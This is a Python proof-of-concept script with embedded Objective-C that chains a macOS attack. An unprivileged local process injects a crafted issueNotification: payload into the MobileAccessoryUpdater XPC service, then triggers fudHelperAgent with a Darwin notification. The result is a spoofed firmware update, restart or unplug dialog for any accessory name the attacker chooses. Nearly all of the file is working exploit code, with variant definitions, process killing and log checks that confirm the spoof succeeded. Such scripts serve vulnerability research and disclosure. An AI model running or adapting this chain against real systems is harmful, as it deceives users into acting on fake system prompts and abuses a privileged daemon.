#!/usr/bin/env python3
"""
uarp_chain_poc.py — Full Chain PoC: UI Spoof via issueNotification:
====================================================================
Version 1.0.0 — zero external dependencies

CHAIN SUMMARY
-------------
  uid=501, no entitlements, no root required

  Step 1: Send issueNotification:(AUNotificationRequest*) to
          com.apple.MobileAccessoryUpdater with crafted payload
          containing accessoryName and requestName.
          → accessoryupdaterd records pending restart/update.

  Step 2: Post Darwin notification to trigger fudHelperAgent.
          → launchd spawns fudHelperAgent as gui/501.

  Step 3: fudHelperAgent opens authenticated defaultClient connection,
          calls retrievePendingMessageInfoFromFud, receives non-empty
          currentRequests (our injected accessory name).
          → processPendingRestartReply: / processPendingUpdateReply:
          → User sees: "Do you want to restart to update your <NAME>?"
          → OR: "Do you want to update your <NAME>?"

IMPACT
------
  - UI spoofing: force arbitrary firmware update dialogs for any
    accessory name, from uid=501 with no entitlements
  - If user clicks Restart/Update: sendRestartUserSelectionToFud:/
    sendUpdateUserSelectionToFud: executes on authenticated
    defaultClient connection — accessoryupdaterd acts on response
  - Trigger vector: any local process, no user interaction required
    to inject the state

WHAT THIS TESTS
---------------
  Variant A: pendingRestartReply  → restart dialog
  Variant B: pendingUpdateReply   → update dialog
  Variant C: auNotificationReply  → unplug/replug dialog
  Variant D: issueNotification: with dict payload (no class needed)
  Variant E: direct AUNotificationRequest class instantiation

Usage
-----
  python3 uarp_chain_poc.py [--variant A|B|C|D] [--name "AirPods Pro"]
                            [--verbose] [--no-trigger]
"""

from __future__ import annotations

import argparse
import os
import subprocess
import sys
import tempfile
import time
from datetime import datetime
from pathlib import Path
from typing import Optional

SCRIPT_VERSION = "1.0.0"
OUTPUT_DIR = Path.cwd() / "logs"

FUD_NOTIFICATION = (
    "com.apple.MobileAccessoryUpdater.defaultClient.restartPending"
)
FUD_AGENT_LABEL = "com.apple.MobileAccessoryUpdater.fudHelperAgent"
MAU_SERVICE = "com.apple.MobileAccessoryUpdater"
OBSERVER_SERVICE = "com.apple.accessoryupdater.observer"

# ---------------------------------------------------------------------------
# ObjC source
# ---------------------------------------------------------------------------

OBJC_SOURCE = r"""
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <dlfcn.h>

static void emit(const char *step, const char *result, const char *detail) {
    printf("RESULT|%s|%s|%s\n", step, result, detail);
    fflush(stdout);
}

/* ── Protocols ── */
@protocol AUDaemonProbe <NSObject>
@optional
- (void)issueNotification:(id)notification;
- (void)progress:(double)p;
- (void)didFind:(BOOL)ok info:(id)i updateAvailable:(BOOL)av
   needsDownload:(BOOL)nd error:(id)e;
@end

/* ── Try to get the real AUNotificationRequest class ── */
static id make_au_notification_request(NSString *accessoryName,
                                        NSString *requestName,
                                        NSDictionary *extra) {
    /* Attempt 1: runtime class lookup */
    Class cls = NSClassFromString(@"AUNotificationRequest");
    if (cls) {
        id obj = [[cls alloc] init];
        /* Try KVC to set properties */
        @try { [obj setValue:accessoryName forKey:@"accessoryName"]; }
        @catch(NSException *e) {}
        @try { [obj setValue:requestName  forKey:@"requestName"];   }
        @catch(NSException *e) {}
        if (extra) {
            for (NSString *k in extra) {
                @try { [obj setValue:extra[k] forKey:k]; }
                @catch(NSException *e) {}
            }
        }
        emit("make_request", "CLASS_FOUND",
             [[NSString stringWithFormat:@"AUNotificationRequest class from runtime, accessory=%@", accessoryName] UTF8String]);
        return obj;
    }

    /* Attempt 2: NSXPCCoder-friendly dictionary */
    emit("make_request", "DICT_FALLBACK",
         "AUNotificationRequest not in runtime, using NSDictionary");
    NSMutableDictionary *d = [NSMutableDictionary dictionary];
    if (accessoryName) d[@"accessoryName"] = accessoryName;
    if (requestName)   d[@"requestName"]   = requestName;
    if (extra)         [d addEntriesFromDictionary:extra];
    return d;
}

static void send_to_service(const char *svc_name, id notification,
                             const char *variant) {
    NSString *svc = [NSString stringWithUTF8String:svc_name];

    void *h = dlopen(
        "/System/Library/PrivateFrameworks/"
        "MobileAccessoryUpdater.framework/MobileAccessoryUpdater",
        RTLD_NOW|RTLD_GLOBAL);

    Protocol *proto =
        NSProtocolFromString(@"AUDaemonProtocol")
     ?: @protocol(AUDaemonProbe);

    NSXPCConnection *conn =
        [[NSXPCConnection alloc] initWithMachServiceName:svc options:0];
    if (!conn) {
        emit(variant, "NO_SERVICE", svc_name);
        return;
    }
    conn.remoteObjectInterface =
        [NSXPCInterface interfaceWithProtocol:proto];

    __block BOOL invalidated = NO;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    conn.invalidationHandler = ^{ invalidated = YES; dispatch_semaphore_signal(sem); };
    conn.interruptionHandler = ^{ invalidated = YES; dispatch_semaphore_signal(sem); };
    [conn resume];

    /* Wait for connection */
    dispatch_time_t dl = dispatch_time(DISPATCH_TIME_NOW,
        (int64_t)(600 * NSEC_PER_MSEC));
    long to = dispatch_semaphore_wait(sem, dl);
    if (!to && invalidated) {
        emit(variant, "CONNECT_DROPPED", svc_name);
        return;
    }
    emit(variant, "CONNECTED", svc_name);

    /* Send issueNotification: */
    __block NSError *xerr = nil;
    dispatch_semaphore_t s2 = dispatch_semaphore_create(0);
    NSDate *t0 = [NSDate date];
    @try {
        id p = [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
            xerr = e;
            dispatch_semaphore_signal(s2);
        }];
        [(id<AUDaemonProbe>)p issueNotification:notification];
    } @catch(NSException *ex) {
        emit(variant, "EXCEPTION",
             [[ex reason] UTF8String]?:"?");
        [conn invalidate];
        return;
    }

    dispatch_time_t d2 = dispatch_time(DISPATCH_TIME_NOW,
        (int64_t)(600 * NSEC_PER_MSEC));
    long to2 = dispatch_semaphore_wait(s2, d2);
    double el = -[t0 timeIntervalSinceNow] * 1000.0;

    if (!to2 && xerr) {
        emit(variant, "XPC_ERROR",
             [[xerr localizedDescription] UTF8String]?:"?");
    } else {
        emit(variant, "DELIVERED",
             [[NSString stringWithFormat:
               @"issueNotification: accepted in %.0fms — "
               @"check fudHelperAgent logs", el] UTF8String]);
    }

    [conn invalidate];
    [NSThread sleepForTimeInterval:0.3];
}

int main(int argc, const char *argv[]) {
    @autoreleasepool {
        if (argc < 4) {
            fprintf(stderr, "Usage: %s <accessoryName> <requestName> "
                    "<variant> [restartOptional=0|1]\n", argv[0]);
            return 1;
        }

        NSString *accName  = [NSString stringWithUTF8String:argv[1]];
        NSString *reqName  = [NSString stringWithUTF8String:argv[2]];
        const char *variant = argv[3];
        BOOL restartOpt = (argc > 4) ? (atoi(argv[4]) != 0) : NO;

        fprintf(stderr, "[chain] accessoryName=%s requestName=%s "
                "variant=%s restartOptional=%d\n",
                argv[1], argv[2], variant, restartOpt);

        NSDictionary *extra = @{
            @"restartOptionalFlag": @(restartOpt),
            @"multipleUpdatesAvailable": @NO,
        };

        id notification = make_au_notification_request(
            accName, reqName, extra);

        fprintf(stderr, "[notification] %s\n",
                [[notification description] UTF8String]);

        /* Send to both endpoints */
        send_to_service([MAU_SERVICE UTF8String],      notification, variant);
        send_to_service([OBSERVER_SERVICE UTF8String], notification, variant);
    }
    return 0;
}
"""

# Substitution needed since OBJC_SOURCE uses Python constant
OBJC_SOURCE = OBJC_SOURCE.replace("[MAU_SERVICE UTF8String]",
    f'"{MAU_SERVICE}"')
OBJC_SOURCE = OBJC_SOURCE.replace("[OBSERVER_SERVICE UTF8String]",
    f'"{OBSERVER_SERVICE}"')

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def run(args: list[str], timeout: float = 30.0) -> tuple[int, str, str]:
    try:
        r = subprocess.run(args, capture_output=True, text=True,
                           timeout=timeout, errors="replace")
        return r.returncode, r.stdout, r.stderr
    except subprocess.TimeoutExpired:
        return -1, "", "timeout"
    except FileNotFoundError:
        return -1, "", f"not found: {args[0]}"
    except Exception as e:
        return -1, "", str(e)


def section(title: str) -> None:
    print(f"\n{'=' * 70}\n  {title}\n{'=' * 70}")


def ok(msg):   print(f"  [+] {msg}")
def warn(msg): print(f"  [!] {msg}")
def info(msg): print(f"      {msg}")
def flag(msg): print(f"  [!!!] {msg}")


def compile_helper(src: str, out_path: str) -> tuple[bool, str]:
    with tempfile.NamedTemporaryFile(suffix=".m", mode="w", delete=False) as f:
        f.write(src)
        src_path = f.name
    rc, _, stderr = run(
        ["clang", "-fobjc-arc", "-framework", "Foundation",
         "-O0", "-o", out_path, src_path], timeout=30.0)
    os.unlink(src_path)
    return (rc == 0), stderr.strip()


def kill_fud():
    rc, stdout, _ = run(["pgrep", "-x", "fudHelperAgent"], timeout=3.0)
    if rc == 0 and stdout.strip():
        pid = stdout.strip().split()[0]
        run(["launchctl", "kill", "SIGTERM",
             f"gui/{os.getuid()}/{FUD_AGENT_LABEL}"], timeout=3.0)
        run(["kill", "-9", pid], timeout=3.0)
        time.sleep(0.5)
        return True
    return False


def fud_running() -> Optional[str]:
    rc, stdout, _ = run(["pgrep", "-x", "fudHelperAgent"], timeout=3.0)
    return stdout.strip().split()[0] if (rc == 0 and stdout.strip()) else None


def trigger_fud() -> Optional[str]:
    run(["notifyutil", "-p", FUD_NOTIFICATION], timeout=3.0)
    for _ in range(20):
        time.sleep(0.2)
        pid = fud_running()
        if pid:
            return pid
    return None


def watch_fud_logs(pid: str, window: float) -> list[str]:
    """Capture fudHelperAgent logs for window seconds."""
    deadline = time.time() + window
    rc, stdout, _ = run(
        ["log", "show",
         "--predicate",
         f'process == "fudHelperAgent" OR processIdentifier == {pid}',
         "--last", f"{int(window + 5)}s",
         "--info", "--style", "compact"],
        timeout=window + 10.0)
    lines = [l for l in stdout.splitlines()
             if l.strip() and not l.startswith("Filtering")]
    return lines


# ---------------------------------------------------------------------------
# Variant definitions
# ---------------------------------------------------------------------------

VARIANTS = {
    "A": {
        "requestName":   "pendingRestartReply",
        "desc":          "Restart dialog: 'Do you want to restart to update your %@?'",
        "restartOpt":    "0",
    },
    "B": {
        "requestName":   "pendingUpdateReply",
        "desc":          "Update dialog: 'Do you want to update your %@?'",
        "restartOpt":    "0",
    },
    "C": {
        "requestName":   "auNotificationRequestReply",
        "desc":          "Unplug/replug dialog: 'Please unplug and replug the %@'",
        "restartOpt":    "0",
    },
    "D": {
        "requestName":   "pendingRestartReply",
        "desc":          "Restart dialog with restartOptional=1 (soft prompt)",
        "restartOpt":    "1",
    },
}

# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main() -> int:
    p = argparse.ArgumentParser(
        description="UARP full chain PoC — UI spoof via issueNotification:",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    p.add_argument("--variant", choices=["A", "B", "C", "D", "ALL"],
                   default="ALL",
                   help="Which notification variant to send (default: ALL)")
    p.add_argument("--name", default="Apple Pencil",
                   help="Accessory name to inject (default: 'Apple Pencil')")
    p.add_argument("--no-trigger", action="store_true",
                   help="Inject state but don't trigger fudHelperAgent")
    p.add_argument("--observe", type=float, default=8.0,
                   help="Seconds to watch fudHelperAgent logs (default: 8)")
    p.add_argument("--verbose", "-v", action="store_true")
    p.add_argument("--output-dir", type=Path, default=OUTPUT_DIR)
    args = p.parse_args()

    print(f"\n{'=' * 70}")
    print(f"  UARP Full Chain PoC  v{SCRIPT_VERSION}")
    print(f"  uid={os.getuid()}  euid={os.geteuid()}")
    print(f"  accessory name: {args.name}")
    print(f"  variant: {args.variant}")
    print(f"{'=' * 70}\n")
    print("  CHAIN:")
    print("  1. inject issueNotification: with AUNotificationRequest")
    print("  2. trigger fudHelperAgent via Darwin notification")
    print("  3. fudHelperAgent reads pending state via authenticated defaultClient")
    print("  4. observe: dialog rendered / firmware operation triggered\n")

    # Compile
    section("Compiling Chain Helper")
    with tempfile.NamedTemporaryFile(suffix="_chain", delete=False) as f:
        helper_path = f.name
    ok_c, err = compile_helper(OBJC_SOURCE, helper_path)
    if not ok_c:
        warn(f"Compile failed:\n{err}")
        try:
            os.unlink(helper_path)
        except OSError:
            pass
        return 1
    ok("Compiled OK")

    # Kill any existing fudHelperAgent for clean run
    if fud_running():
        ok("Killing existing fudHelperAgent for clean state...")
        kill_fud()

    results: list[dict] = []
    variants_to_run = (list(VARIANTS.keys())
                       if args.variant == "ALL" else [args.variant])

    for variant_key in variants_to_run:
        v = VARIANTS[variant_key]
        section(f"Variant {variant_key} — {v['desc']}")

        ok(f"accessoryName:  {args.name}")
        ok(f"requestName:    {v['requestName']}")
        ok(f"restartOptional: {v['restartOpt']}")
        print()

        # Step 1: inject issueNotification:
        ok("Step 1: Injecting issueNotification: with crafted payload...")
        rc, stdout, stderr = run(
            [helper_path, args.name, v["requestName"],
             variant_key, v["restartOpt"]],
            timeout=10.0)

        if args.verbose and stderr.strip():
            for line in stderr.strip().splitlines():
                info(f"  helper: {line}")

        inject_results = []
        for line in stdout.splitlines():
            if line.startswith("RESULT|"):
                parts = line.split("|", 3)
                r = {
                    "step":   parts[1] if len(parts) > 1 else "",
                    "result": parts[2] if len(parts) > 2 else "",
                    "detail": parts[3] if len(parts) > 3 else "",
                }
                inject_results.append(r)
                indicator = {
                    "DELIVERED":       "[+] DELIVERED",
                    "CONNECTED":       "[+] CONNECTED",
                    "CLASS_FOUND":     "[+] CLASS_FOUND",
                    "DICT_FALLBACK":   "[~] DICT_FALLBACK",
                    "XPC_ERROR":       "[-] XPC_ERROR",
                    "EXCEPTION":       "[!] EXCEPTION",
                    "NO_SERVICE":      "[-] NO_SERVICE",
                    "CONNECT_DROPPED": "[-] DROPPED",
                }.get(r["result"], r["result"])
                print(f"    {indicator:25s}  {r['detail'][:80]}")

        delivered = any(r["result"] == "DELIVERED" for r in inject_results)
        class_found = any(r["result"] == "CLASS_FOUND" for r in inject_results)

        if not delivered:
            warn(f"Variant {variant_key}: injection not delivered, skipping trigger")
            results.append({"variant": variant_key, "delivered": False})
            continue

        if class_found:
            flag("AUNotificationRequest class available at runtime — "
                 "real object sent, not dict fallback")

        # Brief settle
        time.sleep(0.5)

        if args.no_trigger:
            ok("--no-trigger set, skipping fudHelperAgent trigger")
            results.append({"variant": variant_key, "delivered": True,
                             "triggered": False})
            continue

        # Step 2: trigger fudHelperAgent
        ok("Step 2: Triggering fudHelperAgent via Darwin notification...")
        pid = trigger_fud()
        if pid:
            ok(f"fudHelperAgent launched (pid={pid})")
        else:
            warn("fudHelperAgent did not launch")
            results.append({"variant": variant_key, "delivered": True,
                             "fud_launched": False})
            continue

        # Step 3: watch logs
        ok(f"Step 3: Watching logs for {args.observe}s...")
        print()
        time.sleep(args.observe)
        logs = watch_fud_logs(pid, args.observe + 5)

        # Analyse
        key_logs = [l for l in logs if any(x in l for x in [
            "pending", "Pending", "currentRequests", "accessory=",
            "restart", "Restart", "update", "Update", "No pending",
            "processPending", "renderUnplug", "sendRestart",
            "sendUpdate", "notification", "Notification",
            "defaultClient", "retrievePending",
        ])]

        result_entry = {
            "variant":      variant_key,
            "delivered":    True,
            "fud_launched": True,
            "fud_pid":      pid,
            "key_logs":     key_logs,
            "total_logs":   len(logs),
        }

        if key_logs:
            print()
            for line in key_logs:
                # Flag the most important outcomes
                if "No pending" in line:
                    info(f"[-] {line.strip()}")
                elif any(x in line for x in [
                    "accessory=", "currentRequests",
                    "processPending", "sendRestart", "sendUpdate",
                    "renderUnplug",
                ]):
                    flag(line.strip())
                else:
                    ok(line.strip())

            # Check for success indicators
            if any("accessory=" in l and "No pending" not in l
                   for l in key_logs):
                flag(f"VARIANT {variant_key}: accessory name found in "
                     f"pending state — state injection WORKED")
                result_entry["state_injected"] = True
            elif any("sendRestart" in l or "sendUpdate" in l
                     for l in key_logs):
                flag(f"VARIANT {variant_key}: fudHelperAgent sent "
                     f"user selection to daemon — FULL CHAIN COMPLETE")
                result_entry["chain_complete"] = True
            elif any("renderUnplug" in l for l in key_logs):
                flag(f"VARIANT {variant_key}: unplug/replug "
                     f"notification rendered — UI SPOOF CONFIRMED")
                result_entry["ui_spoofed"] = True
            elif all("No pending" in l for l in key_logs
                     if "pending" in l.lower()):
                warn(f"Variant {variant_key}: state not picked up — "
                     f"issueNotification: may not set this state")
        else:
            warn("No key log entries — fudHelperAgent found no pending state")

        results.append(result_entry)

        # Kill fudHelperAgent between variants for clean state
        kill_fud()
        time.sleep(0.5)

    try:
        os.unlink(helper_path)
    except OSError:
        pass

    # Summary
    section("CHAIN SUMMARY")
    for r in results:
        v_key = r["variant"]
        if r.get("chain_complete"):
            flag(f"Variant {v_key}: FULL CHAIN COMPLETE — "
                 f"firmware operation triggered")
        elif r.get("ui_spoofed"):
            flag(f"Variant {v_key}: UI SPOOF CONFIRMED — "
                 f"arbitrary accessory dialog rendered")
        elif r.get("state_injected"):
            flag(f"Variant {v_key}: STATE INJECTION CONFIRMED — "
                 f"accessory name in pending state")
        elif r.get("delivered"):
            ok(f"Variant {v_key}: delivered, state not confirmed "
               f"(may need correct AUNotificationRequest fields)")
        else:
            warn(f"Variant {v_key}: not delivered")

    # Write report
    args.output_dir.mkdir(parents=True, exist_ok=True)
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    import json
    report = {
        "timestamp": datetime.now().isoformat(),
        "accessory_name": args.name,
        "results": results,
    }
    out = args.output_dir / f"uarp_chain_poc_{ts}.json"
    out.write_text(json.dumps(report, indent=2, default=str))
    print(f"\n  JSON: {out}\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
